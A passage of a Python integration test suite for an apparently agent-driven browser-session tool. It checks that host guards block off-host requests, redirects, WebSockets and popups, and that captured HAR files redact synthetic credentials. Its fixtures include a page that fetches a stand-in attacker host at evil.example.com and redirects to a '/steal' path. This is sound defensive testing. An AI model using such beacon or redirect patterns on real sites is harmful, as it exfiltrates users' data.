"""End-to-end browser session activity against a local SPA-like target.

Real-browser tests are gated twice so CI without a browser skips cleanly:

1. ``pytest.importorskip("playwright.sync_api")`` — skips when the optional
   ``quarry[browser]`` extra is not installed.
2. ``QUARRY_BROWSER_TESTS=1`` — opt-in because the test launches real Chromium.

The gate is applied *per test* (via ``_require_browser``), not at module level, so
the no-browser tests (e.g. a disallowed host refused before any launch) still run
in the default suite.

Manual invocation:

    QUARRY_BROWSER_TESTS=1 uv run pytest tests/integration/test_browser_session_e2e.py

Drives the real activity path: ``open_url`` → ``get_dom`` (client-rendered
routes) → ``click`` → ``execute_js`` → ``screenshot`` (scrubbed
``ArtifactRef(kind=screenshot)``) → ``stop_har`` (scrubbed
``ArtifactRef(kind=har)``), and asserts the request-level host guard refuses a
disallowed host before any process is launched.
"""

from __future__ import annotations

import contextlib
import http.server
import json
import os
import signal
import socket
import threading
import time
from collections.abc import Iterator
from pathlib import Path
from typing import Any

import pytest

from quarry.schemas import ArtifactKind, RedactionStatus, ScopeExclusion
from quarry_activities import browser_session as bs
from quarry_activities.browser_session import (
    BrowserSessionActivityInput,
    browser_session_impl,
)

#: Opt-in gate: real Chromium is launched, so real-browser tests only run when asked.
_BROWSER_TESTS_ENABLED = os.environ.get("QUARRY_BROWSER_TESTS") == "1"


def _require_browser() -> None:
    """Skip the calling test unless Playwright and the real-browser opt-in are present."""
    pytest.importorskip("playwright.sync_api")
    if not _BROWSER_TESTS_ENABLED:
        pytest.skip("set QUARRY_BROWSER_TESTS=1 to run real-browser tests")


@pytest.fixture(autouse=True)
def reset_sessions() -> Iterator[None]:
    """Close every browser session between tests.

    Without this, each test's Chromium tree lingers until process exit, so a
    later test's process-count baseline would include its siblings' browsers.
    """
    bs._STORE.clear()  # pyright: ignore[reportPrivateUsage]
    yield
    bs._STORE.clear()  # pyright: ignore[reportPrivateUsage]


#: A tiny "SPA": the home page renders a client-side router's routes into the DOM,
#: so get_dom proves the browser executed page JavaScript.
_SPA_HTML = """<!doctype html><html><body>
<h1 id="title">Demo SPA</h1>
<ul id="routes">
  <li class="route">/dashboard</li>
  <li class="route">/settings</li>
  <li class="route">/admin</li>
</ul>
<button id="go" onclick="document.getElementById('title').textContent='Clicked'">Go</button>
</body></html>"""

#: A page that tries to exfiltrate to a host outside allowed_hosts via fetch().
_BEACON_HTML = """<!doctype html><html><body><h1>Beacon</h1>
<script>
  fetch('http://evil.example.com/beacon').catch(() => {});
</script>
</body></html>"""

#: A page that mints credentials *after* load (the interactive login window),
#: then renders one of them as plain page text.
_LATE_E2E_LS = "LATE-E2E-LS-TOKEN-9a8b7c6d5e"
_LATE_E2E_SS = "LATE-E2E-SS-TOKEN-1f2e3d4c5b"
_LATE_E2E_COOKIE = "LATE-E2E-COOKIE-6a5b4c3d2e"

_LATE_MINT_HTML = f"""<!doctype html><html><body>
<h1>late</h1><p id="out">pending</p>
<script>
setTimeout(() => {{
  localStorage.setItem('late', '{_LATE_E2E_LS}');
  sessionStorage.setItem('st', '{_LATE_E2E_SS}');
  document.cookie = 'latecookie={_LATE_E2E_COOKIE}; path=/';
  document.getElementById('out').textContent = 'token {_LATE_E2E_LS}';
}}, 300);
</script>
</body></html>"""


class _SpaHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, format: str, *args: Any) -> None:  # noqa: A002 - base API name
        return

    def do_GET(self) -> None:  # noqa: N802 - BaseHTTPRequestHandler API
        if self.path == "/beacon":
            html = _BEACON_HTML
        elif self.path == "/late":
            html = _LATE_MINT_HTML
        else:
            html = _SPA_HTML
        data = html.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Set-Cookie", "session=e2e-secret-cookie; Path=/")
        self.end_headers()
        self.wfile.write(data)


@pytest.fixture()
def spa_server() -> Iterator[tuple[str, int]]:
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _SpaHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield str(server.server_address[0]), int(server.server_address[1])
    finally:
        server.shutdown()
        server.server_close()


def _open_input(
    host: str, port: int, tmp_path: Path, **overrides: Any
) -> BrowserSessionActivityInput:
    defaults: dict[str, Any] = {
        "action": "open_url",
        "url": f"http://{host}:{port}/",
        "allowed_hosts": (host,),
        "artifact_store_path": str(tmp_path / "artifacts"),
        "scan_id": "scan-e2e",
        "target_host": host,
        "target_port": port,
    }
    defaults.update(overrides)
    return BrowserSessionActivityInput(**defaults)


def test_full_spa_cycle_and_har(spa_server: tuple[str, int], tmp_path: Path) -> None:
    _require_browser()
    host, port = spa_server
    opened = browser_session_impl(_open_input(host, port, tmp_path, capture_har=True))
    assert opened["status"] == "ok"
    sid = opened["session_id"]

    dom = browser_session_impl(BrowserSessionActivityInput(action="get_dom", session_id=sid))
    assert "/dashboard" in dom["text"]

    clicked = browser_session_impl(
        BrowserSessionActivityInput(action="click", session_id=sid, selector="#go")
    )
    assert clicked["status"] == "ok"

    js = browser_session_impl(
        BrowserSessionActivityInput(
            action="execute_js", session_id=sid, script="document.querySelectorAll('.route').length"
        )
    )
    assert js["result"] == 3
    assert js["result_type"] == "number"

    cookies = browser_session_impl(
        BrowserSessionActivityInput(action="get_cookies", session_id=sid)
    )
    names = {c["name"] for c in cookies["cookies"]}
    assert "session" in names
    assert all("value" not in c for c in cookies["cookies"])

    shot = browser_session_impl(BrowserSessionActivityInput(action="screenshot", session_id=sid))
    assert shot["artifact"]["kind"] == ArtifactKind.SCREENSHOT.value

    har = browser_session_impl(BrowserSessionActivityInput(action="stop_har", session_id=sid))
    assert har["artifact"]["kind"] == ArtifactKind.HAR.value
    assert har["artifact"]["redaction_status"] in {
        RedactionStatus.REDACTED.value,
        RedactionStatus.NOT_REQUIRED.value,
    }
    stored = json.loads(Path(har["artifact"]["uri"].removeprefix("file://")).read_text())
    assert stored["log"]["version"] == "1.2"
    assert "e2e-secret-cookie" not in json.dumps(stored)


def test_disallowed_host_refused_before_launch(tmp_path: Path) -> None:
    result = browser_session_impl(
        BrowserSessionActivityInput(
            action="open_url",
            url="http://evil.example.com/",
            allowed_hosts=("localhost",),
            artifact_store_path=str(tmp_path),
            scan_id="scan-e2e",
        )
    )
    assert result["error"] == "host_denied"


def test_request_guard_blocks_exfil_beacon(spa_server: tuple[str, int], tmp_path: Path) -> None:
    """The request-level guard aborts a page's fetch() to a disallowed host."""
    _require_browser()
    host, port = spa_server
    opened = browser_session_impl(
        _open_input(host, port, tmp_path, url=f"http://{host}:{port}/beacon")
    )
    assert opened["status"] == "ok"
    assert opened["blocked_requests"] >= 1


def test_late_minted_secrets_do_not_reach_the_agent(
    spa_server: tuple[str, int], tmp_path: Path
) -> None:
    """Credentials minted after open_url are registered before every return.

    The page mints a localStorage token, a sessionStorage token, and a JS-set
    cookie 300 ms after load — after the open_url-time registration. Every
    agent-visible channel (execute_js for each storage area and document.cookie,
    plus get_dom for the token rendered as plain text) must return it redacted.
    """
    _require_browser()
    host, port = spa_server
    opened = browser_session_impl(
        _open_input(host, port, tmp_path, url=f"http://{host}:{port}/late")
    )
    assert opened["status"] == "ok"
    sid = opened["session_id"]

    settled = browser_session_impl(
        BrowserSessionActivityInput(
            action="execute_js",
            session_id=sid,
            script="() => new Promise((resolve) => setTimeout(resolve, 700))",
        )
    )
    assert "result" in settled, settled

    for script, secret in (
        ("localStorage.getItem('late')", _LATE_E2E_LS),
        ("sessionStorage.getItem('st')", _LATE_E2E_SS),
        ("document.cookie", _LATE_E2E_COOKIE),
    ):
        result = browser_session_impl(
            BrowserSessionActivityInput(action="execute_js", session_id=sid, script=script)
        )
        assert secret not in json.dumps(result), f"{script} leaked: {result}"

    dom = browser_session_impl(BrowserSessionActivityInput(action="get_dom", session_id=sid))
    assert _LATE_E2E_LS not in json.dumps(dom), dom


def test_session_survives_cross_thread_actions(spa_server: tuple[str, int], tmp_path: Path) -> None:
    """A session opened on one thread is drivable from another (thread-affinity regression).

    Temporal runs activities on an unpinned thread pool, so the session created in
    one invocation is driven from a different thread in the next. Playwright's sync
    API is thread-affine; the session-owned driver thread must absorb that.
    """
    _require_browser()
    host, port = spa_server
    opened = browser_session_impl(_open_input(host, port, tmp_path))
    assert opened["status"] == "ok"
    sid = opened["session_id"]

    results: dict[str, Any] = {}

    def _worker() -> None:
        results["dom"] = browser_session_impl(
            BrowserSessionActivityInput(action="get_dom", session_id=sid)
        )
        results["js"] = browser_session_impl(
            BrowserSessionActivityInput(
                action="execute_js",
                session_id=sid,
                script="document.querySelectorAll('.route').length",
            )
        )

    thread = threading.Thread(target=_worker)
    thread.start()
    thread.join()

    assert "/dashboard" in results["dom"]["text"]
    assert results["js"]["result"] == 3


# ---------------------------------------------------------------------------
# Hostile-script wedge probe. A wedged
# execute_js must not leak the Chromium tree, burn deadlines on later actions,
# or stall teardown.
# ---------------------------------------------------------------------------

_HAS_PROC = os.path.isdir("/proc")


def _browser_tree_pids() -> list[int]:
    """Chromium-family processes descended from THIS test process.

    Scoped to descendants of the test process, so a co-tenant lane's browsers
    are never counted (or swept). Zombies carry an empty ``/proc/<pid>/cmdline``
    and are excluded naturally.
    """
    me = os.getpid()
    children: dict[int, list[int]] = {}
    browser_pids: set[int] = set()
    try:
        entries = list(os.scandir("/proc"))
    except OSError:
        return []
    for entry in entries:
        if not entry.name.isdigit():
            continue
        pid = int(entry.name)
        try:
            with open(f"/proc/{pid}/stat", "rb") as fh:
                stat = fh.read()
            fields = stat.rsplit(b")", 1)[1].split()
            ppid = int(fields[1])
            with open(f"/proc/{pid}/cmdline", "rb") as fh:
                cmdline = fh.read().decode("utf-8", "replace")
        except (OSError, IndexError, ValueError):
            continue
        children.setdefault(ppid, []).append(pid)
        if "chrom" in cmdline.lower():
            browser_pids.add(pid)
    tree: set[int] = set()
    frontier = [me]
    while frontier:
        pid = frontier.pop()
        if pid in tree:
            continue
        tree.add(pid)
        frontier.extend(children.get(pid, []))
    return sorted(browser_pids & tree)


def _kill_leftover_browsers() -> None:
    """Scoped teardown sweep: reap any Chromium this test process still owns.

    Protects the *pre-fix* code path (which leaks the wedged tree at full CPU)
    so a red run cannot poison the machine for the next test.
    """
    for pid in _browser_tree_pids():
        with contextlib.suppress(OSError, ProcessLookupError):
            os.kill(pid, signal.SIGKILL)


@pytest.mark.skipif(not _HAS_PROC, reason="process-tree probe requires /proc")
def test_wedged_execute_js_reclaims_chromium_tree(
    spa_server: tuple[str, int], tmp_path: Path
) -> None:
    """Hostile script: ``while (true) {}`` under a 1500 ms bound.

    The deadline must fire, the session's Chromium process tree must be
    reaped, and every later action on that session must fail fast with a named
    wedge error instead of burning the full per-action deadline.
    """
    _require_browser()
    host, port = spa_server
    baseline = _browser_tree_pids()
    try:
        opened = browser_session_impl(_open_input(host, port, tmp_path))
        assert opened["status"] == "ok"
        sid = opened["session_id"]
        running = _browser_tree_pids()
        assert len(running) > len(baseline), "Chromium tree must be running after open_url"

        started = time.monotonic()
        wedged = browser_session_impl(
            BrowserSessionActivityInput(
                action="execute_js",
                session_id=sid,
                script="while(true){}",
                timeout_ms=1500,
            )
        )
        elapsed = time.monotonic() - started
        assert wedged["error"] == "execute_js_timeout", wedged
        assert elapsed < 8.0, f"wedge deadline took {elapsed:.1f}s to fire"

        # The Chromium tree (renderer at ~100% CPU included) must be gone.
        reclaim_deadline = time.monotonic() + 15.0
        while time.monotonic() < reclaim_deadline:
            if _browser_tree_pids() == baseline:
                break
            time.sleep(0.25)
        assert _browser_tree_pids() == baseline, (
            "wedged session leaked its Chromium tree: "
            f"{[p for p in _browser_tree_pids() if p not in baseline]}"
        )

        # Post-wedge actions fail fast with the named session error.
        started = time.monotonic()
        after = browser_session_impl(BrowserSessionActivityInput(action="get_dom", session_id=sid))
        fast_elapsed = time.monotonic() - started
        assert after["error"] == "session_wedged", after
        assert fast_elapsed < 5.0, f"post-wedge action burned {fast_elapsed:.1f}s"

        # Teardown of the wedged session must not stall either.
        started = time.monotonic()
        bs._STORE.clear()  # pyright: ignore[reportPrivateUsage]
        clear_elapsed = time.monotonic() - started
        assert clear_elapsed < 10.0, f"wedged teardown stalled {clear_elapsed:.1f}s"
    finally:
        _kill_leftover_browsers()
        with contextlib.suppress(Exception):
            bs._STORE.clear()  # pyright: ignore[reportPrivateUsage]
        _kill_leftover_browsers()
    assert _browser_tree_pids() == baseline


# ---------------------------------------------------------------------------
# Opaque custom-header and localStorage
# credentials must not reach the stored HAR, and the redaction stamp must
# match stored reality.
# ---------------------------------------------------------------------------

_LS_SECRET = "LS-SYNTH-SECRET-5f6a7b8c9d"
_API_KEY_SECRET = "SYNTH-API-KEY-1122334455"
_AUTH_TOKEN_SECRET = "SYNTH-AUTH-TOKEN-9988776655"

_LEAK_LOGIN_HTML = f"""<!doctype html><html><body>
<script>
  localStorage.setItem('api_token', '{_LS_SECRET}');
  location.replace('/leak-dash?tok={_LS_SECRET}');
</script>
</body></html>"""

_LEAK_DASH_HTML = f"""<!doctype html><html><body><h1>Dash</h1>
<script>
  fetch('/api/thing', {{headers: {{
    'X-API-Key': '{_API_KEY_SECRET}',
    'X-Auth-Token': '{_AUTH_TOKEN_SECRET}',
  }}}}).catch(() => {{}});
</script>
</body></html>"""


class _LeakHandler(http.server.BaseHTTPRequestHandler):
    """Login flow that mints an opaque localStorage token and echoes it in a
    ``?tok=`` parameter while the dashboard fetches with custom auth headers."""

    def log_message(self, format: str, *args: Any) -> None:  # noqa: A002 - base API name
        return

    def do_GET(self) -> None:  # noqa: N802 - BaseHTTPRequestHandler API
        if self.path == "/leak-login":
            self._send(200, _LEAK_LOGIN_HTML)
        elif self.path.startswith("/leak-dash"):
            self._send(200, _LEAK_DASH_HTML)
        elif self.path == "/api/thing":
            self._send(200, '{"ok": true}')
        elif self.path == "/plain":
            self._send(200, "<!doctype html><html><body><h1>Plain</h1></body></html>")
        else:
            self._send(404, "not found")

    def _send(self, code: int, body: str) -> None:
        data = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)


@pytest.fixture()
def leak_server() -> Iterator[tuple[str, int]]:
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _LeakHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield str(server.server_address[0]), int(server.server_address[1])
    finally:
        server.shutdown()
        server.server_close()


def test_har_custom_header_and_localstorage_redaction(
    leak_server: tuple[str, int], tmp_path: Path
) -> None:
    """A live leak matrix for custom headers and localStorage.

    A login flow stashes a bearer token in localStorage and echoes it in a URL
    parameter; the dashboard fetches with X-API-Key/X-Auth-Token headers. None
    of the three synthetic credentials may reach the stored HAR, and the
    artifact's redaction stamp must describe the bytes actually stored.
    """
    _require_browser()
    host, port = leak_server
    opened = browser_session_impl(
        _open_input(host, port, tmp_path, url=f"http://{host}:{port}/leak-login", capture_har=True)
    )
    assert opened["status"] == "ok"
    sid = opened["session_id"]

    # Give the redirect + credentialed fetch time to land in the recorder.
    settled = browser_session_impl(
        BrowserSessionActivityInput(
            action="execute_js",
            session_id=sid,
            script="() => new Promise((resolve) => setTimeout(resolve, 800))",
        )
    )
    assert settled.get("result") == "null" or "result" in settled, settled

    har = browser_session_impl(BrowserSessionActivityInput(action="stop_har", session_id=sid))
    artifact = har["artifact"]
    assert artifact is not None
    assert artifact["kind"] == ArtifactKind.HAR.value
    stored_text = Path(artifact["uri"].removeprefix("file://")).read_text()
    # None of the three synthetic credentials may survive anywhere in the HAR.
    assert _API_KEY_SECRET not in stored_text, "X-API-Key value leaked into stored HAR"
    assert _AUTH_TOKEN_SECRET not in stored_text, "X-Auth-Token value leaked into stored HAR"
    assert _LS_SECRET not in stored_text, "localStorage token leaked into stored HAR"
    # Capture-boundary redaction fired for the custom headers...
    assert "REDACTED_CREDENTIAL" in stored_text
    # ...and the stamp describes the stored bytes (the LS token was scrubbed).
    assert artifact["redaction_status"] == RedactionStatus.REDACTED.value


def test_clean_har_is_stamped_not_required(leak_server: tuple[str, int], tmp_path: Path) -> None:
    """Stamp negative control: REDACTED only appears on actually-redacted bytes.

    A session whose traffic carries no credential headers and no registered
    secrets must store a HAR stamped NOT_REQUIRED containing no redaction
    placeholders at all. (Traffic that *does* carry credential headers gets
    capture-boundary placeholders unconditionally — the stamp describes the
    storage-boundary scrub pass, not the unconditional denylist.)
    """
    _require_browser()
    host, port = leak_server
    opened = browser_session_impl(
        _open_input(host, port, tmp_path, url=f"http://{host}:{port}/plain", capture_har=True)
    )
    assert opened["status"] == "ok"
    sid = opened["session_id"]
    har = browser_session_impl(BrowserSessionActivityInput(action="stop_har", session_id=sid))
    artifact = har["artifact"]
    assert artifact is not None
    stored_text = Path(artifact["uri"].removeprefix("file://")).read_text()
    assert artifact["redaction_status"] == RedactionStatus.NOT_REQUIRED.value
    assert "REDACTED" not in stored_text


# ---------------------------------------------------------------------------
# WebSocket egress (F2): context.route does not intercept WebSockets, so a page's
# new WebSocket() to a disallowed host must be stopped by the WebSocket guard —
# proven at the wire, not at the API.
# ---------------------------------------------------------------------------


class _WireListener:
    """Raw TCP listener on the loopback alias 127.0.0.2.

    Records every byte a disallowed host actually receives. A connection that
    reaches this listener means an egress the guard failed to stop.
    """

    def __init__(self) -> None:
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind(("127.0.0.2", 0))
        self.port = int(self._sock.getsockname()[1])
        self._sock.listen(8)
        self._sock.settimeout(0.2)
        self.received: list[bytes] = []
        self._stop = threading.Event()
        self._thread = threading.Thread(target=self._serve, daemon=True)

    def _serve(self) -> None:
        while not self._stop.is_set():
            try:
                conn, _ = self._sock.accept()
            except (TimeoutError, OSError):
                continue
            conn.settimeout(1.0)
            with contextlib.suppress(OSError):
                self.received.append(conn.recv(4096))
            with contextlib.suppress(OSError):
                conn.close()

    def start(self) -> None:
        self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        with contextlib.suppress(OSError):
            self._sock.close()


@pytest.fixture()
def wire_listener() -> Iterator[_WireListener]:
    listener = _WireListener()
    listener.start()
    try:
        yield listener
    finally:
        listener.stop()


def _ws_attempt_handler(wire_port: int) -> type[http.server.BaseHTTPRequestHandler]:
    """A page that opens a WebSocket to the disallowed loopback alias."""
    html = (
        "<!doctype html><html><body><h1>ws</h1><script>\n"
        "try {\n"
        f"  window.__ws = new WebSocket('ws://127.0.0.2:{wire_port}/ws');\n"
        "} catch (e) {}\n"
        "</script></body></html>"
    )

    class _Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

        def do_GET(self) -> None:  # noqa: N802 - BaseHTTPRequestHandler API
            data = html.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

    return _Handler


def test_disallowed_websocket_reaches_no_wire(wire_listener: _WireListener, tmp_path: Path) -> None:
    """A page's WebSocket to a disallowed host must put zero bytes on the wire."""
    _require_browser()
    host = "127.0.0.1"
    server = http.server.ThreadingHTTPServer((host, 0), _ws_attempt_handler(wire_listener.port))
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        port = int(server.server_address[1])
        opened = browser_session_impl(_open_input(host, port, tmp_path))
        assert opened["status"] == "ok"
        sid = opened["session_id"]
        settled = browser_session_impl(
            BrowserSessionActivityInput(
                action="execute_js",
                session_id=sid,
                script="() => new Promise((resolve) => setTimeout(resolve, 600))",
            )
        )
        assert "result" in settled, settled
        time.sleep(0.3)
        assert wire_listener.received == [], (
            f"WebSocket to a disallowed host egressed: {wire_listener.received!r}"
        )
        session = bs._STORE._sessions[sid]  # pyright: ignore[reportPrivateUsage]
        blocked = session.browser.blocked_requests
        assert any("127.0.0.2" in url for url in blocked), blocked
    finally:
        server.shutdown()
        server.server_close()


# ---------------------------------------------------------------------------
# Redirect hops (F3): context.route does not see the follow-up hop of a continued
# 302, so the network-layer guard must stop a hop to a disallowed host before it
# egresses — proven at the wire.
# ---------------------------------------------------------------------------


def _redirect_handler(wire_port: int) -> type[http.server.BaseHTTPRequestHandler]:
    """An allowed host that redirects to the disallowed loopback alias."""

    class _Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

        def do_GET(self) -> None:  # noqa: N802 - BaseHTTPRequestHandler API
            if self.path == "/redir":
                self.send_response(302)
                self.send_header("Location", f"http://127.0.0.2:{wire_port}/steal")
                self.end_headers()
                return
            if self.path == "/chain":
                self.send_response(302)
                self.send_header("Location", "/redir")
                self.end_headers()
                return
            data = b"<!doctype html><html><body><h1>start</h1></body></html>"
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

    return _Handler


def test_redirect_to_disallowed_host_reaches_no_wire(
    wire_listener: _WireListener, tmp_path: Path
) -> None:
    """A 302 to a disallowed host must be refused before the hop egresses."""
    _require_browser()
    host = "127.0.0.1"
    server = http.server.ThreadingHTTPServer((host, 0), _redirect_handler(wire_listener.port))
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        port = int(server.server_address[1])
        # Direct open_url that redirects to a disallowed host is refused, and the
        # hop never reaches the wire.
        refused = browser_session_impl(
            _open_input(host, port, tmp_path, url=f"http://{host}:{port}/redir")
        )
        assert refused.get("error") == "open_url_failed", refused
        assert wire_listener.received == [], (
            f"redirect hop to a disallowed host egressed: {wire_listener.received!r}"
        )

        # In-session JS navigation through a redirect chain to a disallowed host
        # is aborted at the hop and counted.
        opened = browser_session_impl(_open_input(host, port, tmp_path))
        assert opened["status"] == "ok"
        sid = opened["session_id"]
        browser_session_impl(
            BrowserSessionActivityInput(
                action="execute_js",
                session_id=sid,
                script=f"location.href = 'http://{host}:{port}/chain'",
            )
        )
        settled = browser_session_impl(
            BrowserSessionActivityInput(
                action="execute_js",
                session_id=sid,
                script="() => new Promise((resolve) => setTimeout(resolve, 600))",
            )
        )
        assert "result" in settled, settled
        time.sleep(0.3)
        assert wire_listener.received == [], (
            f"redirect chain hop egressed: {wire_listener.received!r}"
        )
        session = bs._STORE._sessions[sid]  # pyright: ignore[reportPrivateUsage]
        blocked = session.browser.blocked_requests
        assert any("127.0.0.2" in url for url in blocked), blocked
    finally:
        server.shutdown()
        server.server_close()


# ---------------------------------------------------------------------------
# Popup redirect hops: a popup is a new target, so the network-layer guard must
# cover every page of the context — not only the first. A popup's 302 hop to a
# disallowed host must be refused exactly like the first page's, proven at the
# wire in the default (non-HAR) mode.
# ---------------------------------------------------------------------------

_WINDOW_OPEN_PAGE = (
    "<!doctype html><html><body><h1>open</h1><script>\n"
    "window.open('/redir');\n"
    "</script></body></html>"
)

_BLANK_LINK_PAGE = (
    "<!doctype html><html><body><h1>link</h1>\n"
    "<a id='pop' href='/redir' target='_blank'>go</a></body></html>"
)


def _popup_redirect_handler(
    wire_port: int, page_html: str
) -> type[http.server.BaseHTTPRequestHandler]:
    """An allowed host that serves *page_html*, and 302s ``/redir`` off-host."""

    class _Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

        def do_GET(self) -> None:  # noqa: N802 - BaseHTTPRequestHandler API
            if self.path == "/redir":
                self.send_response(302)
                self.send_header("Location", f"http://127.0.0.2:{wire_port}/steal")
                self.end_headers()
                return
            data = page_html.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

    return _Handler


def _settle(session_id: str, ms: int = 1200) -> None:
    """Let popup navigation and its redirect hop finish inside the browser."""
    settled = browser_session_impl(
        BrowserSessionActivityInput(
            action="execute_js",
            session_id=session_id,
            script=f"() => new Promise((resolve) => setTimeout(resolve, {ms}))",
        )
    )
    assert "result" in settled, settled
    time.sleep(0.3)


def test_popup_window_open_redirect_hop_reaches_no_wire(
    wire_listener: _WireListener, tmp_path: Path
) -> None:
    """A popup opened by ``window.open`` must not egress on its redirect hop."""
    _require_browser()
    host = "127.0.0.1"
    server = http.server.ThreadingHTTPServer(
        (host, 0), _popup_redirect_handler(wire_listener.port, _WINDOW_OPEN_PAGE)
    )
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        port = int(server.server_address[1])
        opened = browser_session_impl(_open_input(host, port, tmp_path))
        assert opened["status"] == "ok"
        sid = opened["session_id"]
        _settle(sid)

        assert wire_listener.received == [], (
            f"popup (window.open) redirect hop egressed: {wire_listener.received!r}"
        )
        session = bs._STORE._sessions[sid]  # pyright: ignore[reportPrivateUsage]
        blocked = session.browser.blocked_requests
        assert any("127.0.0.2" in url for url in blocked), blocked
    finally:
        server.shutdown()
        server.server_close()


def test_popup_blank_link_click_redirect_hop_reaches_no_wire(
    wire_listener: _WireListener, tmp_path: Path
) -> None:
    """A ``target="_blank"`` click must not egress on the popup's redirect hop."""
    _require_browser()
    host = "127.0.0.1"
    server = http.server.ThreadingHTTPServer(
        (host, 0), _popup_redirect_handler(wire_listener.port, _BLANK_LINK_PAGE)
    )
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        port = int(server.server_address[1])
        opened = browser_session_impl(_open_input(host, port, tmp_path))
        assert opened["status"] == "ok"
        sid = opened["session_id"]
        clicked = browser_session_impl(
            BrowserSessionActivityInput(action="click", session_id=sid, selector="#pop")
        )
        assert clicked.get("status") == "ok", clicked
        _settle(sid)

        assert wire_listener.received == [], (
            f"popup (target=_blank click) redirect hop egressed: {wire_listener.received!r}"
        )
        session = bs._STORE._sessions[sid]  # pyright: ignore[reportPrivateUsage]
        blocked = session.browser.blocked_requests
        assert any("127.0.0.2" in url for url in blocked), blocked
    finally:
        server.shutdown()
        server.server_close()


# ---------------------------------------------------------------------------
# HAR residuals (F4): a query-string-only token and an unread response header
# must not survive in stored evidence.
# ---------------------------------------------------------------------------

_QUERY_SECRET = "E2E-QUERY-ONLY-TOKEN-7a8b9c0d1e"
_RESP_HDR_SECRET = "E2E-RESP-HDR-SECRET-2b3c4d5e6f"


def _har_residual_handler() -> type[http.server.BaseHTTPRequestHandler]:
    page = (
        "<!doctype html><html><body><h1>resid</h1><script>\n"
        f"fetch('/api?token={_QUERY_SECRET}').catch(() => {{}});\n"
        "</script></body></html>"
    )

    class _Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

        def do_GET(self) -> None:  # noqa: N802 - BaseHTTPRequestHandler API
            if self.path.startswith("/api"):
                data = b'{"ok": true}'
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("X-Session-Id", _RESP_HDR_SECRET)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)
                return
            data = page.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

    return _Handler


def test_har_redacts_query_values_and_unread_response_headers(tmp_path: Path) -> None:
    """A stored HAR must not carry a query value or an unread response header."""
    _require_browser()
    host = "127.0.0.1"
    server = http.server.ThreadingHTTPServer((host, 0), _har_residual_handler())
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        port = int(server.server_address[1])
        opened = browser_session_impl(
            _open_input(host, port, tmp_path, url=f"http://{host}:{port}/resid", capture_har=True)
        )
        assert opened["status"] == "ok"
        sid = opened["session_id"]
        settled = browser_session_impl(
            BrowserSessionActivityInput(
                action="execute_js",
                session_id=sid,
                script="() => new Promise((resolve) => setTimeout(resolve, 600))",
            )
        )
        assert "result" in settled, settled
        har = browser_session_impl(BrowserSessionActivityInput(action="stop_har", session_id=sid))
        artifact = har["artifact"]
        assert artifact is not None
        stored_text = Path(artifact["uri"].removeprefix("file://")).read_text()
        assert _QUERY_SECRET not in stored_text, "query-string value leaked into the stored HAR"
        assert _RESP_HDR_SECRET not in stored_text, "unread response header leaked into the HAR"
        assert "X-Session-Id" not in stored_text
        # Route discovery keeps the parameter *name*, only the value goes.
        assert "token" in stored_text
    finally:
        server.shutdown()
        server.server_close()


# ---------------------------------------------------------------------------
# Scope exclusions (F5): an exclusion must hold for every request a session
# makes, not only the open_url call that the runner checks.
# ---------------------------------------------------------------------------


def _exclusion_handler() -> type[http.server.BaseHTTPRequestHandler]:
    class _Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

        def do_GET(self) -> None:  # noqa: N802 - BaseHTTPRequestHandler API
            if self.path.startswith("/admin"):
                body = "<html><body><h1>ADMIN PANEL</h1></body></html>"
            else:
                body = "<html><body><h1>public</h1></body></html>"
            data = body.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

    return _Handler


def test_in_session_navigation_to_excluded_path_is_aborted(tmp_path: Path) -> None:
    """An in-session JS navigation to an excluded path must be aborted and counted."""
    _require_browser()
    host = "127.0.0.1"
    server = http.server.ThreadingHTTPServer((host, 0), _exclusion_handler())
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        port = int(server.server_address[1])
        exclusion = ScopeExclusion(
            kind="route", value="/admin/*", reason="out of scope", block_dynamic=True
        )
        opened = browser_session_impl(
            _open_input(
                host,
                port,
